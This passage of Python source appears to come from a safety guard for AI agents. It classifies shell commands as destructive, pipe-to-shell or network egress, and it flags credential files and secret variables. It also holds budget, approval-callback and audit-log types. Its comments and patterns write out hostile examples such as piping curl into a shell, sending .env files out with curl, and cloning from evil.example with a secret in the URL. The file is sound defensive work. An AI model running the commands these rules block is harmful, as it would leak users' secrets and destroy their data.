    # in command position (wrapped spellings included, invocation
    # arguments bound); a definition alone runs nothing.
    for body in _invocation_bodies(cmd):
        for rule in shell_denylist_hits(body, _depth + 1):
            add(rule)

    # Command/process substitution: analyze the inside, and block
    # executing fetched code (eval "$(curl ...)", bash <(curl ...),
    # source <(curl ...)).
    for m in re.finditer(r"\$\(([^()]*)\)|`([^`]*)`|<\(([^()]*)\)", cmd):
        inner = next(g for g in m.groups() if g is not None)
        for rule in shell_denylist_hits(inner, _depth + 1):
            add(rule)
        before = cmd[:m.start()]
        if re.search(r"\b(curl|wget)\b", inner) and re.search(
                r"\b(eval|source|sh|bash|zsh|fish|dash|python3?|"
                r"perl|ruby|node|php)\b[^;&|]*$"
                r"|(?:^|[;&|]\s*)\.\s*$", before):
            add("pipe_to_shell")

    for pipeline in _split_pipelines(cmd):
        stage_cmds = [_command_and_args(_tokens(s))[0] for s in pipeline]
        # Anything piped into a shell/interpreter executes as code:
        # curl|bash, echo <b64>|base64 -d|sh, printf '...'|sh.
        if len(pipeline) > 1 and any(
                c in _SHELLS or c in _INTERPRETERS
                for c in stage_cmds[1:]):
            add("pipe_to_shell")
        # SQL drop arriving on stdin: echo 'drop table x' | psql
        if any(c in _SQL_CLIENTS for c in stage_cmds) and \
                _SQL_DROP_RE.search(" ".join(pipeline)):
            add("sql_drop")
        if any(c in _SQL_CLIENTS for c in stage_cmds) and \
                _sql_wipe(" ".join(pipeline)):
            add("sql_wipe")
        # Mongo wipes arriving on stdin: echo 'db.users.drop()'
        # | mongosh prod
        if any(c in ("mongo", "mongosh") for c in stage_cmds) and \
                _MONGO_WIPE_RE.search(" ".join(pipeline)):
            add("infra_destroy")
        # HBase and ZooKeeper wipes arriving on stdin:
        # echo "truncate 'users'" | hbase shell and
        # echo 'deleteall /app' | zkCli.sh run the literal.
        if any(c == "hbase" for c in stage_cmds) and \
                _HBASE_WIPE_RE.search(" ".join(pipeline)):
            add("infra_destroy")
        if any(c in ("zkCli.sh", "zkCli")
               for c in stage_cmds) and re.search(
                r"\b(?:deleteall|rmr)\s+/", " ".join(pipeline)):
            add("infra_destroy")
        # Cache wipes arriving on stdin: echo FLUSHALL |
        # redis-cli runs the flush, and flush_all piped to a
        # raw socket tool empties memcached. Only the stages
        # before the client count, so a key named flushall in
        # the client argv stays allowed. A scan of every key
        # (no pattern, or pattern *) piped into xargs DEL or
        # UNLINK empties the database key by key; a prefixed
        # pattern scopes the delete and stays allowed.
        for i, c in enumerate(stage_cmds):
            prior = " ".join(pipeline[:i])
            if c in ("redis-cli", "valkey-cli", "keydb-cli") \
                    and re.search(
                        r"\bflush(?:all|db)\b"
                        r"|\bdebug\s+(?:segfault|panic)\b"
                        r"|\bconfig\s+set\s+"
                        r"(?:dir|dbfilename)\b"
                        r"|\bacl\s+setuser\b[^|]*"
                        r"(?:nopass|allkeys|allcommands"
                        r"|\+@(?:all|dangerous|admin)|~\*)"
                        r"|\bfunction\s+"
                        r"(?:flush|load\s+replace)\b"
                        r"|\bmodule\s+load\b",
                        prior, re.I):
                add("infra_destroy")
            if c in ("nc", "ncat", "netcat", "telnet", "socat") \
                    and re.search(r"\bflush_all\b", prior, re.I):
                add("infra_destroy")
        joined = " ".join(pipeline)
        _pm = re.search(r"--pattern[= ]\s*['\"]?([^\s'\"]+)",
                        joined, re.I)
        _scan_pattern = _pm.group(1) if _pm else None
        if any(c in ("redis-cli", "valkey-cli", "keydb-cli")
               for c in stage_cmds) \
                and re.search(r"\bxargs\b", joined, re.I) \
                and re.search(r"\b(?:del|unlink)\b", joined, re.I) \
                and (re.search(
                        r"\bkeys\s+['\"]?\*['\"]?(?:\s|\||$)",
                        joined, re.I)
                     or (re.search(r"--scan\b", joined, re.I)
                         and _scan_pattern in (None, "*"))):
            add("infra_destroy")
        # lftp commands arriving on stdin run as written:
        # echo 'mirror --delete src dst' | lftp host
        if "lftp" in stage_cmds and re.search(
                r"\bmirror\b[^;]*--(?:delete|Remove-source-files)\b",
                " ".join(pipeline)):
            add("infra_destroy")
        # A literal piped into crontab/at runs later, as written.
        for body in _scheduled_bodies(pipeline):
            for rule in shell_denylist_hits(body, _depth + 1):
                add(rule)
        for stage in pipeline:
            for rule in _stage_hits(stage, _depth):
                add(rule)
    return hits


# Shell commands that move data off the machine. The shell tool is
# not egress as a whole (ls, git status, tests), but a curl/gh/dig/
# socket stage inside it is: without this, `curl -d <secret> ...`
# skipped the secret scan, split-secret coverage, and the lethal
# trifecta that an http_post tool gets, because only the denylist
# ever looked at shell commands. Classification is command-position
# like the denylist, so `grep curl docs/` and `echo dig` stay local.
_EGRESS_COMMANDS = {
    "curl", "wget", "aria2c", "axel", "nc", "ncat", "netcat", "socat",
    "telnet", "ftp", "lftp", "sftp", "scp", "rsync", "dig", "nslookup",
    "host", "ping", "ssh", "mosh", "sendmail", "http", "https", "xh",
    "curlie", "grpcurl", "websocat", "wscat", "surge", "gnutls-cli",
    "iperf3", "hurl", "newman", "hey", "wrk", "vegeta", "ab",
    "ldapsearch", "ldapmodify", "ldapadd", "snmpget", "snmpwalk",
    "snmpbulkget", "snmpset", "tftp", "atftp", "msmtp", "ssmtp",
    "httpd", "darkhttpd", "miniserve",
}
# Publishing subcommands: the payload is whatever the flags carry,
# and a package/deploy upload ships the workspace itself, so a
# secret named in the flags (or the trifecta) must gate it like
# curl. Install/build/test subcommands of the same tools stay local.
_EGRESS_SUBCOMMANDS = {
    "git": {("push",), ("send-email",), ("send-pack",),
            ("archive",)},
    # Tunnels publish a local port to the internet; config/status
    # forms of the same tools stay local (handled below where a
    # bare subcommand would over-fire).
    "ngrok": {("http",), ("tcp",), ("tls",)},
    "bore": {("local",)},
    "signal-cli": {("send",)},
    "keybase": {("chat", "send")},
    "ipfs": {("add",), ("pin", "add"), ("name", "publish")},
    "sentry-cli": {("send-event",), ("upload-dif",)},
    "influx": {("write",)},
    "telegram-send": {()},
    "hg": {("push",)},
    "svn": {("commit",), ("ci",)},
    "azcopy": {("copy",), ("sync",), ("cp",)},
    "wrangler": {("deploy",), ("publish",)},
    "firebase": {("deploy",)},
    "supabase": {("functions", "deploy"), ("db", "push")},
    "railway": {("up",), ("deploy",)},
    "terraform": {("apply",)},
    "pulumi": {("up",)},
    "ansible-playbook": {()},
    "gh": {("api",), ("gist", "create"), ("issue", "create"),
           ("issue", "comment"), ("pr", "create"), ("pr", "comment"),
           ("release", "create"), ("release", "upload")},
    "aws": {("s3", "cp"), ("s3", "sync"), ("s3api", "put-object"),
            ("s3api", "get-object"),
            ("lambda", "update-function-code"),
            ("lambda", "create-function"), ("lambda", "invoke"),
            ("sqs", "send-message"), ("sns", "publish"),
            ("ses", "send-email"), ("ses", "send-raw-email"),
            ("kinesis", "put-record"), ("events", "put-events")},
    "gsutil": {("cp",), ("rsync",), ("mv",)},
    "gcloud": {("storage", "cp"), ("storage", "rsync"),
               ("storage", "mv"), ("functions", "deploy"),
               ("functions", "call"), ("pubsub", "topics", "publish"),
               ("run", "deploy"), ("app", "deploy")},
    "az": {("storage", "blob", "upload"),
           ("storage", "blob", "upload-batch"),
           ("webapp", "deploy"), ("webapp", "up"),
           ("functionapp", "deployment")},
    "s3cmd": {("put",), ("sync",)},
    "swift": {("upload",)},
    "mvn": {("deploy",)},
    "mvnw": {("deploy",)},
    "gradle": {("publish",)},
    "gradlew": {("publish",)},
    "dotnet": {("nuget", "push")},
    "nuget": {("push",)},
    "mix": {("hex.publish",)},
    "sbt": {("publish",)},
    "conan": {("upload",)},
    "jfrog": {("rt", "upload"), ("rt", "u")},
    "glab": {("issue", "create"), ("issue", "note"),
             ("mr", "create"), ("mr", "note"),
             ("release", "create"), ("release", "upload")},
    "tea": {("issues", "create"), ("pulls", "create"),
            ("releases", "create")},
    "hub": {("issue", "create"), ("pull-request",)},
    "jira": {("issue", "create")},
    "mc": {("cp",), ("mirror",)},
    "b2": {("upload-file",), ("sync",)},
    "rclone": {("copy",), ("sync",), ("move",), ("copyto",)},
    "docker": {("push",)},
    "podman": {("push",)},
    "buildah": {("push",)},
    "skopeo": {("copy",)},
    "oras": {("push",)},
    "helm": {("push",), ("upgrade",), ("install",)},
    "kubectl": {("cp",), ("exec",), ("apply",), ("create",),
                ("replace",)},
    "npm": {("publish",)},
    "pnpm": {("publish",)},
    "yarn": {("publish",), ("npm", "publish")},
    "bun": {("publish",)},
    "deno": {("publish",)},
    "cargo": {("publish",)},
    "twine": {("upload",)},
    "gem": {("push",)},
    "uv": {("publish",)},
    "poetry": {("publish",)},
    "hatch": {("publish",)},
    "flit": {("publish",)},
    "vercel": {("deploy",)},
    "netlify": {("deploy",)},
    "fly": {("deploy",)},
    "flyctl": {("deploy",)},
    "openssl": {("s_client",)},
}
# Network APIs by name, not bare module mentions: print('urllib')
# is prose, urllib.request.urlopen(...) is a channel. Covers the
# stdlib clients of each interpreter plus the common HTTP libraries
# a one-liner reaches for (axios, paramiko, curl_exec, ...).
_INTERPRETER_EGRESS_RE = re.compile(
    r"socket\.(?:socket|create_connection|getaddrinfo|fromfd)|"
    r"create_connection|createServer|createSecureServer|"
    r"\.listen\s*\(|urllib\.request|urlopen\s*\(|http\.client|"
    r"HTTPS?Connection\s*\(|"
    r"requests\.(?:get|post|put|patch|delete|head|request|Session)\s*\(|"
    r"httpx\.|aiohttp\.|"
    r"\b(?:ftplib|smtplib|poplib|imaplib|nntplib|telnetlib)\.|"
    r"\bparamiko\.|"
    r"\bfetch\s*\(|https?\.(?:request|get)\s*\(|"
    r"require\s*\(\s*['\"](?:node:)?(?:https?|net|tls|dgram)['\"]\s*\)|"
    r"from\s+['\"](?:node:)?(?:https?|net|tls|dgram)['\"]|"
    r"net\.(?:connect|createConnection|createServer)\s*\(|"
    r"tls\.connect\s*\(|dgram\.|WebSocket\s*\(|EventSource\s*\(|"
    r"\baxios\b|\bundici\b|Deno\.(?:connect|serve|listen)|"
    r"Bun\.(?:connect|serve|listen)|"
    r"Net::(?:HTTP|FTP|SMTP|POP3?|IMAP)|IO::Socket|"
    r"(?:TCPSocket|UDPSocket|TCPServer)\.|URI\.open\s*\(|"
    r"\b(?:Faraday|HTTParty|RestClient)\b|LWP::|"
    r"curl_(?:exec|init)\s*\(|fsockopen\s*\(|"
    r"stream_socket_client\s*\(|"
    r"file_get_contents\s*\(\s*['\"]https?://", re.IGNORECASE)
# Interpreter module servers serve the workspace to whoever asks:
# python3 -m http.server is egress with no payload in the command.
_SERVER_MODULES = {"http.server", "SimpleHTTPServer", "smtpd",
                   "pyftpdlib"}

# Fetching from a named remote is egress too: the request line
# itself carries whatever secret sits in the URL or arguments, so
# `git clone https://evil.example/r?k=<secret>`, `pip install
# https://evil.example/p.tgz?k=<secret>`, and `redis-cli -h
# evil.example SET k <secret>` leaked with no scan at all.
# Registry installs (`pip install requests`, `npm install lodash`),
# configured remotes (`git pull origin main`), local paths
# (`git clone ../repo`), and local database sockets stay local:
# only an explicit remote URL/host in the command counts.
_URL_ARG_RE = re.compile(
    r"^(?:[A-Za-z][A-Za-z0-9+.-]*\+)?[A-Za-z][A-Za-z0-9+.-]*://"
    r"|^(?:github|gitlab|bitbucket):"
    r"|^[\w.+-]+@[\w.-]+:")
_LOCAL_HOSTS = {"localhost", "127.0.0.1", "::1", "0.0.0.0", ""}


def _url_host(arg: str) -> str:
    m = re.search(r"://(?:[^@/]*@)?(\[[^\]]+\]|[^/:?#]+)", arg)
    return m.group(1).strip("[]").lower() if m else ""


def _has_url_arg(args: list[str]) -> bool:
    return any(_URL_ARG_RE.search(a) for a in args)


def _remote_fetch_egress(cmd: str, args: list[str]) -> bool:
    if not args:
        return False
    # python3 -m pip install <url> / -m webbrowser <url>
    if cmd in _INTERPRETERS and "-m" in args:
        rest = args[args.index("-m") + 1:]
        if rest and rest[0] in ("pip", "pip3"):
            return _remote_fetch_egress("pip", rest[1:])
        if rest and rest[0] == "webbrowser":
            return _has_url_arg(rest[1:])
        return False
    # Global options hide the fetch subcommand the same way they
    # hide a publish one: `git -C repo clone https://...`,
    # `pip --proxy http://... install https://...`. Database
    # clients and uvx/open keep their whole arg list: their host
    # or URL can sit inside a leading flag's value.
    if cmd in ("git", "hg", "svn", "pip", "pip3", "uv", "npm",
               "pnpm", "yarn", "bun", "go", "cargo", "gem"):
        args = _subcommand_args(cmd, args)
        if not args:
            return False
    sub = args[0]
    if cmd == "git" and sub in ("clone", "fetch", "pull", "ls-remote"):
        return _has_url_arg(args[1:])
    if cmd == "hg" and sub in ("clone", "pull", "incoming"):
        return _has_url_arg(args[1:])
    if cmd == "svn" and sub in ("checkout", "co", "update", "up",
                                "export", "info", "list", "ls"):
        return _has_url_arg(args[1:])
    if cmd in ("pip", "pip3") and sub in ("install", "download"):
        return _has_url_arg(args[1:])
    if cmd == "uv" and (
            args[:2] in (["pip", "install"], ["tool", "install"],
                         ["tool", "run"])
            or sub in ("add",)):
        return _has_url_arg(args[1:])
    if cmd == "uvx":
        return _has_url_arg(args)
    if cmd in ("npm", "pnpm", "yarn", "bun") and sub in (
            "add", "install", "i"):
        return _has_url_arg(args[1:])
    if cmd == "go" and sub in ("get", "install", "download") or \
            cmd == "go" and args[:2] == ["mod", "download"]:
        # Module paths start with a domain; ./... and plain names
        # are local or stdlib.
        return any(re.match(r"^[\w-]+\.[\w.-]+/", a)
                   for a in args[1:] if not a.startswith("-"))
    if cmd == "cargo" and sub in ("install", "add"):
        return _has_url_arg(args[1:])
    if cmd == "gem" and sub == "install":
        return _has_url_arg(args[1:])
    if cmd in ("open", "xdg-open"):
        return any(a.startswith(("http://", "https://")) for a in args)
    if cmd in ("psql", "mysql", "mariadb", "mongosh", "mongo",
               "redis-cli", "mysqlsh", "clickhouse-client", "cqlsh"):
        for i, a in enumerate(args):
            if "://" in a and _url_host(a) not in _LOCAL_HOSTS:
                return True
            host = ""
            if a in ("-h", "--host") and i + 1 < len(args):
                host = args[i + 1]
            elif a.startswith("--host="):
                host = a.split("=", 1)[1]
            elif a.startswith("-h") and len(a) > 2:
                host = a[2:]
            if host and host.lower() not in _LOCAL_HOSTS \
                    and not host.startswith("/"):
                return True
        # cqlsh takes the host positionally.
        if cmd == "cqlsh":
            pos = [a for a in args if not a.startswith("-")]
            return bool(pos) and pos[0].lower() not in _LOCAL_HOSTS
    return False


def _stage_egress(stage: str, depth: int) -> bool:
    tokens = _tokens(stage)
    if not tokens:
        return False
    cmd, args = _command_and_args(tokens)
    if cmd in _EGRESS_COMMANDS:
        return True
    if _remote_fetch_egress(cmd, args):
        return True
    if cmd in ("mail", "mutt") and any(
            a.startswith("-") and "s" in a[1:] for a in args):
        return True
    # getent hosts <name> is a DNS query; other getent databases
    # (passwd, group) are local lookups.
    if cmd == "getent" \
            and _subcommand_args(cmd, args)[:1] == ["hosts"]:
        return True
    # Tunnel runners with no publish subcommand: lt/frpc run the
    # tunnel as their whole job; --help/--version stay local.
    # cloudflared tunnel run/--url publishes, info/list do not.
    # tailscale serve/funnel publish unless turning it off.
    if cmd in ("lt", "frpc"):
        return bool(args) and not any(
            a in ("-h", "--help", "-v", "--version") for a in args)
    if cmd == "cloudflared" \
            and _subcommand_args(cmd, args)[:1] == ["tunnel"]:
        return not any(a in ("info", "list", "login", "create",
                             "delete", "cleanup")
                       for a in _subcommand_args(cmd, args)[1:2])
    if cmd == "tailscale" and _subcommand_args(cmd, args)[:1] in (
            ["serve"], ["funnel"]):
        return not any(a in ("status", "off", "reset")
                       for a in _subcommand_args(cmd, args)[1:])
    if cmd == "gpg" and "--send-keys" in args:
        return True
    # Backup to a named remote repository uploads the workspace;
    # a local-path repository stays local.
    if cmd == "restic" and "backup" in args:
        for i, a in enumerate(args):
            repo = ""
            if a in ("-r", "--repo") and i + 1 < len(args):
                repo = args[i + 1]
            elif a.startswith("--repo="):
                repo = a.split("=", 1)[1]
            if re.match(r"(?:s3|gs|azure|b2|sftp|rest|swift|"
                        r"rclone):", repo):
                return True
    if cmd in ("borg", "borg2") \
            and _subcommand_args(cmd, args)[:1] == ["create"]:
        return any(a.startswith("ssh://")
                   or re.match(r"^[\w.+-]+@[\w.-]+:", a)
                   for a in args[1:])
    if cmd == "duplicity":
        return any("://" in a and not a.startswith("file://")
                   and _url_host(a) not in _LOCAL_HOSTS
                   for a in args)
    # Message-broker publish to a named remote broker; the
    # default/localhost broker stays local like a local database.
    if cmd in ("mosquitto_pub", "kafka-console-producer",
               "nats", "amqp-publish"):
        if cmd == "nats" \
                and _subcommand_args(cmd, args)[:1] != ["pub"]:
            return False
        for i, a in enumerate(args):
            host = ""
            if a in ("-h", "--host", "--broker-list",
                     "--bootstrap-server", "--server", "-s",
                     "--url") and i + 1 < len(args):
                host = args[i + 1]
            elif "=" in a and a.split("=", 1)[0] in (
                    "--host", "--broker-list",
                    "--bootstrap-server", "--server", "--url"):
                host = a.split("=", 1)[1]
            if not host:
                continue
            if "://" in host:
                host = _url_host(host)
            host = host.split(",")[0].split(":")[0].strip("[]")
            if host and host.lower() not in _LOCAL_HOSTS:
                return True
        return False
    if cmd in _INTERPRETERS and "-m" in args:
        rest = args[args.index("-m") + 1:]
        if rest and rest[0] in _SERVER_MODULES:
            return True
    # php -S host:port is the built-in web server.
    if cmd == "php" and "-S" in args:
        return True
    sub_args = _subcommand_args(cmd, args)
    for sub in _EGRESS_SUBCOMMANDS.get(cmd, ()):
        if tuple(sub_args[:len(sub)]) == sub:
            # git archive is local unless it reads a remote repo.
            if cmd == "git" and sub == ("archive",) and not any(
                    a.startswith("--remote") for a in args):
                continue
            return True
    # A build that pushes is an upload; a plain build stays local.
    if cmd in ("docker", "buildah", "podman") and "--push" in args:
        return True
    # Static servers serve the workspace: npx serve, ruby httpd.
    if cmd in ("npx", "bunx") or (
            cmd in ("yarn", "pnpm") and sub_args[:1] == ["dlx"]):
        rest = [a for a in sub_args if not a.startswith("-")]
        if rest and rest[0] == "dlx":
            rest = rest[1:]
        if rest and rest[0] in ("serve", "http-server",
                                "live-server"):
            return True
    if cmd == "ruby" and "httpd" in args:
        return True
    # Container/VM exec runs its inner command on the other side:
    # docker exec box curl ... is curl egress, docker exec box ls
    # is not. The first positional is the container/instance.
    if depth < 3 and (
            (cmd in ("docker", "podman", "nerdctl", "lxc", "incus",
                     "multipass") and sub_args[:1] == ["exec"])
            or (cmd == "vagrant" and sub_args[:1] == ["ssh"])):
        rest = sub_args[1:]
        if cmd == "vagrant":
            for flag in ("-c", "--command"):
                if flag in rest:
                    inner = " ".join(rest[rest.index(flag) + 1:])
                    return bool(shell_egress_channels(inner,
                                                      depth + 1))
            return False
        value_flags = {"-e", "--env", "-u", "--user", "-w",
                       "--workdir", "--env-file"}
        i = 0
        while i < len(rest) and rest[i].startswith("-") \
                and rest[i] != "--":
            i += 2 if rest[i] in value_flags else 1
        if i < len(rest) and rest[i] == "--":
            i += 1
        # Skip the container/instance name, then an optional --.
        i += 1
        if i < len(rest) and rest[i] == "--":
            i += 1
        if i < len(rest):
            return bool(shell_egress_channels(
                " ".join(rest[i:]), depth + 1))
        return False
    if cmd == "find":
        for flag in ("-exec", "-execdir", "-ok", "-okdir"):
            if flag in args:
                rest = args[args.index(flag) + 1:]
                if rest and _stage_egress(" ".join(rest), depth + 1):
                    return True
    # Nested command strings run their contents: bash -c 'curl ...',
    # eval 'curl ...', su/flock/env -c/-S forms.
    if depth < 3:
        inner = ""
        if cmd in _SHELLS and "-c" in args:
            inner = " ".join(args[args.index("-c") + 1:])
        elif cmd in _SHELLS or cmd in ("at", "batch", "crontab"):
            # bash<<<'curl ...' and at now <<< 'curl ...' run the
            # literal; a crontab schedule strips first.
            inner = _herestring_arg(args)
            if cmd == "crontab":
                inner = _cron_inner(inner)
        elif cmd == "eval" and args:
            inner = " ".join(args)
        else:
            inner = _nested_command_string(cmd, args)
        if inner and shell_egress_channels(inner, depth + 1):
            return True
    # Command strings other tools run for the caller reach the
    # network the same way: perl -e 'system("curl ...")',
    # sed '1e curl ...', vim -c '!curl ...',
    # tar --to-command='curl ...' are curl egress; the same
    # shapes carrying ls stay local.
    if depth < 3:
        for inner in _carried_command_strings(cmd, args, stage):
            if shell_egress_channels(inner, depth + 1):
                return True
    # Interpreter one-liners reach the network by API name; a script
    # file argument is not analyzed (documented limit, like delete).
    # Code flags differ per runtime: -c/-e, node/bun --eval, deno
    # eval, php -r, and a herestring feeding stdin.
    if cmd in _INTERPRETERS and (
            any(f in args for f in ("-c", "-e", "--eval"))
            or (cmd == "deno"
                and _subcommand_args(cmd, args)[:1] == ["eval"])
            or (cmd == "php" and "-r" in args)
            or "<<<" in args):
        return bool(_INTERPRETER_EGRESS_RE.search(stage))
    return False


def shell_egress_channels(command: str, _depth: int = 0) -> list[str]:
    """Egress channel names a shell command uses, [] when it is local.

    Any pipeline stage that talks to the network makes the whole
    command egress, so `cat .env | curl -d @- ...` is judged by the
    same secret scan as an egress tool. A bare URL in an echo/grep
    argument is a mention, not a channel."""
    if _depth > 3 or not command.strip():
        return []
    cmd = _normalize_shell(command)
    channels: list[str] = []
    # bash /dev/tcp: the redirect itself is the connection.
    if re.search(r"[<>]&?\s*/dev/(?:tcp|udp)/", cmd):
        channels.append("dev_tcp")
    # Command/process substitution runs its inside: $(curl -d ...),
    # diff <(curl ...) file. The inside is judged on its own.
    for m in re.finditer(r"\$\(([^()]*)\)|`([^`]*)`|<\\(([^()]*)\\)", cmd):
        inner = next(g for g in m.groups() if g is not None)
        for channel in shell_egress_channels(inner, _depth + 1):
            if channel not in channels:
                channels.append(channel)
    # Function/alias bodies run when invoked later; a definition
    # alone is not egress. Same for a literal piped into a
    # scheduler: it runs as written, schedule stripped.
    for body in _invocation_bodies(cmd):
        for channel in shell_egress_channels(body, _depth + 1):
            if channel not in channels:
                channels.append(channel)
    for pipeline in _split_pipelines(cmd):
        for body in _scheduled_bodies(pipeline):
            for channel in shell_egress_channels(body, _depth + 1):
                if channel not in channels:
                    channels.append(channel)
        for stage in pipeline:
            if _stage_egress(stage, _depth):
                name = _command_and_args(_tokens(stage))[0] or "shell"
                if name not in channels:
                    channels.append(name)
    # Interpreter code fed on stdin (heredoc, herestring handled in
    # the stage check, or a pipe into a bare interpreter) has no -c
    # flag and its body splits into pseudo-stages, so judge the
    # whole command by API name. A script-file argument means stdin
    # is data, not code, and stays unanalyzed.
    if _INTERPRETER_EGRESS_RE.search(cmd):
        for pipeline in _split_pipelines(cmd):
            for i, stage in enumerate(pipeline):
                name, args = _command_and_args(_tokens(stage))
                if name not in _INTERPRETERS:
                    continue
                script = [a for a in args
                          if not a.startswith("-") and a != "-"
                          and "<<" not in a]
                stdin_code = any("<<" in a for a in args) or \
                    (i > 0 and not script)
                if stdin_code and name not in channels:
                    channels.append(name)
    return channels


# Credential sources an egress command can carry without the secret
# ever appearing literally: a private file named as the payload
# (curl -d @.env, scp ~/.ssh/id_rsa host:, cat credentials | curl),
# an environment dump piped out, or a secret-named variable expanded
# into the payload ($AWS_SECRET_ACCESS_KEY). Templates and public
# keys are not sources; a private name used only as a download
# destination (curl -o .env) is inbound, not a leak.
_CREDENTIAL_TOKEN_RE = re.compile(
    r"(?i)(?:^|[\s'\"=@<(:,])"
    r"(?:[^\s'\"]*/)?"
    r"(\.env(?:\.[A-Za-z0-9_-]+)?|credentials?|\.git-credentials|"
    r"\.npmrc|\.netrc|\.pypirc|\.terraformrc|\.vault-token|"
    r"\.dockercfg|\.kube/config|\.docker/config\.json|"
    r"id_(?:rsa|ed25519|ecdsa|dsa)(?:\.pem)?|"
    r"[^\s'\"]*\.(?:pem|key|p12|pfx|keystore|tfvars)|"
    r"[^\s'\"]*secret[^\s'\"]*)"
    r"(?=$|[\s'\")\],;:])")
_SECRET_VAR_RE = re.compile(
    r"\$\{?([A-Za-z_][A-Za-z0-9_]*"
    r"(?:SECRET|TOKEN|PASSWORD|PASSWD|API_?KEY|PRIVATE_?KEY|"
    r"CREDENTIAL)[A-Za-z0-9_]*)\}?")
_ENV_TEMPLATE_SUFFIXES = {"example", "sample", "template", "dist",
                          "defaults"}


def _shell_credential_source(command: str) -> Optional[str]:
    """Name of the credential source an egress command carries."""
    cmd = _normalize_shell(command)
    var = _SECRET_VAR_RE.search(cmd)
    if var:
        return f"environment variable {var.group(1)}"
    for pipeline in _split_pipelines(cmd):
        # env is a wrapper to _command_and_args, so a bare `env`
        # stage resolves to no command; read the raw first token.
        stage_cmds = []
        for s in pipeline:
            toks = _tokens(s)
            stage_cmds.append(
                toks[0].rsplit("/", 1)[-1] if toks else "")
        if len(pipeline) > 1 and any(
                c in ("env", "printenv", "set") for c in stage_cmds):
            return "environment dump"
    if re.search(r"\$\(\s*(?:env|printenv)\s*\)|`\s*(?:env|printenv)\s*`",
                 cmd):
        return "environment dump"
    # Drop download destinations before looking for a source name.
    scrubbed = re.sub(
        r"(?:^|\s)(?:-o|--output|-O|--output-document)(?:\s+|=)\S+",
        " ", cmd)
    for m in _CREDENTIAL_TOKEN_RE.finditer(scrubbed):
        name = m.group(1)
        if name.lower().endswith(".pub"):
            continue
        if name.startswith(".env.") and \
                name[5:].lower() in _ENV_TEMPLATE_SUFFIXES:
            continue
        return f"credential file {name}"
    return None


def pin_hash(name: str, description: str, schema: str = "") -> str:
    payload = "\x00".join([name, description, schema]).encode("utf-8")
    return hashlib.sha256(payload).hexdigest()


# ---------------------------------------------------------------- types


class Blocked(Exception):
    """A tool call was blocked by policy before it ran."""

    def __init__(self, tool: str, rules: list[str], detail: str, diff: str = ""):
        self.tool = tool
        self.rules = list(rules)
        self.detail = detail
        self.diff = diff
        super().__init__(f"BLOCKED {tool} [{', '.join(self.rules)}] {detail}")

    @property
    def rule(self) -> str:
        return self.rules[0] if self.rules else "blocked"


class BudgetExceeded(Blocked):
    pass


@dataclass
class Budget:
    """Per-task hard limits. Any one exceeded stops the task."""

    max_calls: int = 100
    max_tokens: int = 100_000
    max_cost_usd: float = 1.00
    calls: int = 0
    tokens: int = 0
    cost_usd: float = 0.0

    def charge(self, tokens: int, cost_usd: float) -> Optional[str]:
        """Return the exceeded limit name, or None if within budget."""
        if self.calls + 1 > self.max_calls:
            return f"max_calls={self.max_calls}"
        if self.tokens + tokens > self.max_tokens:
            return f"max_tokens={self.max_tokens}"
        if self.cost_usd + cost_usd > self.max_cost_usd + 1e-12:
            return f"max_cost_usd={self.max_cost_usd}"
        self.calls += 1
        self.tokens += tokens
        self.cost_usd += cost_usd
        return None


@dataclass(frozen=True)
class ApprovalRequest:
    """What an approval callback is asked to judge: one irreversible
    call, its arguments (a copy; mutating them changes nothing), and
    the dry-run diff a human would read. diff_hash is the SHA-256 of
    that diff, recorded in the audit log so replay can prove exactly
    which rendering was approved without storing the diff itself."""

    tool: str
    args: dict
    diff: str
    diff_hash: str


@dataclass
class Policy:
    freeze: bool = False  # block every mutation (enforced code freeze)
    allow_irreversible: bool = False  # gate email/payment style tools
    max_delete_rows: int = 100  # blast-radius cap for one DB delete
    block_secret_egress: bool = True
    block_lethal_trifecta: bool = True
    # Called with an ApprovalRequest for an irreversible call that
    # passes every other rule; True approves that one call, False (or
    # an exception) blocks it. None keeps the default deny. Approval
    # never overrides another violation: a call that also leaks a
    # secret or trips the lethal trifecta is blocked without asking.
    approval_callback: Optional[Callable[[ApprovalRequest], bool]] = None
    # Who approved, as written to the audit log. Empty falls back to
    # the callback's qualified name.
    approval_identity: str = ""


def console_approval(
    identity: str = "console",
    input_fn: Callable[[str], str] = input,
    output: Callable[[str], Any] = print,
) -> Callable[[ApprovalRequest], bool]:
    """Approval callback for local agents: print the dry-run diff and
    read a yes/no. Only an explicit y/yes approves; anything else,
    including EOF or Ctrl-C at the prompt, denies."""

    def approve(request: ApprovalRequest) -> bool:
        output(f"txguard: irreversible call to {request.tool!r} needs approval")
        output(request.diff)
        try:
            answer = input_fn("Approve this exact call? [y/N] ")
        except (EOFError, KeyboardInterrupt):
            return False
        return answer.strip().lower() in ("y", "yes")

    approve.__qualname__ = identity  # type: ignore[attr-defined]
    return approve


@dataclass
class Tool:
    name: str
    description: str
    func: Callable[..., Any]
    mutating: bool = False
    egress: bool = False  # data leaves the boundary (HTTP, email, PR...)
    private: bool = False  # reads private data
    untrusted: bool = False  # returns untrusted content (web, issues...)
    irreversible: bool = False  # cannot be undone (sent mail, payment)
    cost_usd: float = 0.0
    schema: str = ""
    diff: Optional[Callable[[dict], str]] = None  # dry-run diff renderer
    snapshot: Optional[Callable[[dict], Callable[[], None]]] = None
    journaled: bool = False  # builtin snapshots itself (files / DB tables)
    pin: str = field(init=False)

    def __post_init__(self) -> None:
        self.pin = pin_hash(self.name, self.description, self.schema)


@dataclass
class AuditEntry:
    tool: str
    verdict: str  # "allowed" | "blocked"
    rules: list[str]
    detail: str
    at: float = field(default_factory=time.time)
    # Budget counters at verdict time (calls/tokens/cost_usd plus the
    # limits they were charged against), captured by Guard._record.
    budget: dict = field(default_factory=dict)
    # Approval record for irreversible calls judged by a callback:
    # {identity, decision, diff_hash}. The diff itself is not stored.
    approval: dict = field(default_factory=dict)

    def to_dict(self) -> dict:
        """JSONL export shape. Detail is scrubbed by the Guard before
        recording, so no secret value reaches this dict."""
        record = {
            "timestamp": datetime.fromtimestamp(
                self.at, tz=timezone.utc).isoformat(),
            "tool": self.tool,
            "verdict": self.verdict,
            "rules": list(self.rules),
            "detail": self.detail,
            "budget": dict(self.budget),
        }
        if self.approval:
            record["approval"] = dict(self.approval)
        return record


@dataclass
class RollbackReport:
    restored: list[str]
    non_rollbackable: list[str]
    hash_before: str
    hash_after: str
    # Items rollback refused to overwrite because their current state no
    # longer matches the agent's after-image: a concurrent edit landed
    # after the transaction, and preserving it beats restoring the prior
    # state. A non-empty list explains a hash_match of False.
    conflicts: list[str] = field(default_factory=list)

    @property
    def hash_match(self) -> bool:
